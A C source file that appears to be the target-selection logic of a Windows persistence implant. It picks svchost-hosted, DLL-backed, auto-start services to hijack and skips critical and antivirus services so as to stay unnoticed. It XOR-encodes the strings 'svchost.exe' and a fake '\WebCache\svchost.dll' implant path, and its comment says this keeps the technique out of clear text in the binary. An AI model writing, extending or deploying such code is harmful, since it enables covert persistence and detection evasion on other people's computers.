#include "fivenine_logic.h"

#include <string.h>

/*
 * Services that must never be hijacked: critical boot/system services,
 * security and antivirus components. Kept here so the matching logic stays
 * host-testable without Win32.
 */
static const char *const FIVENINE_BLOCKLIST[] = {"wuauserv",
                                                 "BITS",
                                                 "Themes",
                                                 "EventLog",
                                                 "Schedule",
                                                 "DcomLaunch",
                                                 "RpcSs",
                                                 "RpcEptMapper",
                                                 "Dhcp",
                                                 "Dnscache",
                                                 "LanmanServer",
                                                 "LanmanWorkstation",
                                                 "Netman",
                                                 "NlaSvc",
                                                 "WinDefend",
                                                 "SecurityHealthService",
                                                 "mpssvc",
                                                 "WlanSvc",
                                                 "ShellHWDetection",
                                                 "AudioEndpointBuilder",
                                                 "Audiosrv",
                                                 "CryptSvc",
                                                 "DeviceInstall",
                                                 "DsmSvc",
                                                 "gpsvc",
                                                 "iphlpsvc",
                                                 "lmhosts",
                                                 "netprofm",
                                                 "nsi",
                                                 "PlugPlay",
                                                 "Power",
                                                 "ProfSvc",
                                                 "SamSs",
                                                 "SENS",
                                                 "Spooler",
                                                 "SysMain",
                                                 "UserManager",
                                                 "W32Time",
                                                 "Winmgmt",
                                                 "WpnService",
                                                 "AppXSvc",
                                                 "StateRepository",
                                                 "CDPSvc",
                                                 "WSearch",
                                                 "Wecsvc",
                                                 "FontCache",
                                                 "TermService",
                                                 "BrokerInfrastructure",
                                                 "CoreMessagingRegistrar",
                                                 "LSM",
                                                 "StorSvc",
                                                 "TimeBrokerSvc",
                                                 "TokenBroker",
                                                 "WdiServiceHost",
                                                 "WdiSystemHost",
                                                 "WinHttpAutoProxySvc",
                                                 "WudfSvc",
                                                 "MapsBroker",
                                                 "UsoSvc",
                                                 "hidserv",
                                                 "bthserv",
                                                 "BFE",
                                                 "KeyIso",
                                                 "MSiSCSI",
                                                 "VSS",
                                                 "SessionEnv",
                                                 "seclogon",
                                                 "TapiSrv",
                                                 "Appinfo",
                                                 "CscService",
                                                 "Netlogon",
                                                 "wmiApSrv",
                                                 "RasMan",
                                                 "WbioSrvc",
                                                 "TrkWks",
                                                 "DusmSvc",
                                                 "EventSystem",
                                                 "OneSyncSvc",
                                                 "WpnUserService",
                                                 "UmRdpService",
                                                 "SstpSvc",
                                                 "QWAVE",
                                                 NULL};

/*
 * Obfuscated service strings (XOR 0x5A). Decoded at runtime so the hijack
 * target and technique names never appear in clear text in the binary.
 */
enum { FVN_STR_KEY = 0x5A };

static const unsigned char FVN_E_SVCHOST_EXE[11] = {0x29, 0x2C, 0x39, 0x32, 0x35, 0x29,
                                                    0x2E, 0x74, 0x3F, 0x22, 0x3F};
static const unsigned char FVN_E_WEBCACHE_DLL[21] = {0x06, 0x0D, 0x3F, 0x38, 0x19, 0x3B, 0x39,
                                                     0x32, 0x3F, 0x06, 0x29, 0x2C, 0x39, 0x32,
                                                     0x35, 0x29, 0x2E, 0x74, 0x3E, 0x36, 0x36};

static void fvn_decode(char *out, const unsigned char *encoded, size_t len) {
    for (size_t i = 0U; i < len; i++) {
        out[i] = (char)(encoded[i] ^ FVN_STR_KEY);
    }
    out[len] = '\0';
}

static char fivenine_lower(char c) {
    if (c >= 'A' && c <= 'Z') {
        return (char)(c + ('a' - 'A'));
    }
    return c;
}

static bool fivenine_ci_starts_with(const char *text, const char *prefix, size_t prefix_len) {
    for (size_t i = 0U; i < prefix_len; i++) {
        if (text[i] == '\0') {
            return false;
        }
        if (fivenine_lower(text[i]) != fivenine_lower(prefix[i])) {
            return false;
        }
    }
    return true;
}

bool fivenine_ci_equals(const char *a, const char *b) {
    if (a == NULL || b == NULL) {
        return false;
    }
    while (*a != '\0' && *b != '\0') {
        if (fivenine_lower(*a) != fivenine_lower(*b)) {
            return false;
        }
        a++;
        b++;
    }
    return *a == *b;
}

bool fivenine_ci_contains(const char *haystack, const char *needle) {
    if (haystack == NULL || needle == NULL || needle[0] == '\0') {
        return false;
    }
    const size_t needle_len = strlen(needle);
    for (const char *cursor = haystack; *cursor != '\0'; cursor++) {
        if (fivenine_ci_starts_with(cursor, needle, needle_len)) {
            return true;
        }
    }
    return false;
}

bool fivenine_is_blocked(const char *name) {
    if (name == NULL) {
        return true;
    }
    for (size_t i = 0U; FIVENINE_BLOCKLIST[i] != NULL; i++) {
        if (fivenine_ci_equals(name, FIVENINE_BLOCKLIST[i])) {
            return true;
        }
    }
    return false;
}

bool fivenine_dll_is_implant(const char *dll, const char *implant_dll) {
    if (dll == NULL || dll[0] == '\0') {
        return false;
    }
    if (implant_dll != NULL && implant_dll[0] != '\0' && fivenine_ci_equals(dll, implant_dll)) {
        return true;
    }

    char webcache_dll[32] = {0};
    fvn_decode(webcache_dll, FVN_E_WEBCACHE_DLL, sizeof(FVN_E_WEBCACHE_DLL));
    return fivenine_ci_contains(dll, webcache_dll);
}

bool fivenine_candidate_eligible(const fivenine_candidate_info_s *info, bool require_auto,
                                 const char *implant_dll) {
    if (info == NULL) {
        return false;
    }
    if (info->is_disabled) {
        return false;
    }
    if (require_auto && !info->is_auto_start) {
        return false;
    }
    char svchost_exe[16] = {0};
    fvn_decode(svchost_exe, FVN_E_SVCHOST_EXE, sizeof(FVN_E_SVCHOST_EXE));
    if (info->binary_path == NULL || strstr(info->binary_path, svchost_exe) == NULL) {
        return false;
    }
    if (!info->has_dll) {
        return false;
    }
    if (fivenine_dll_is_implant(info->dll, implant_dll)) {
        return false;
    }
    return true;
}
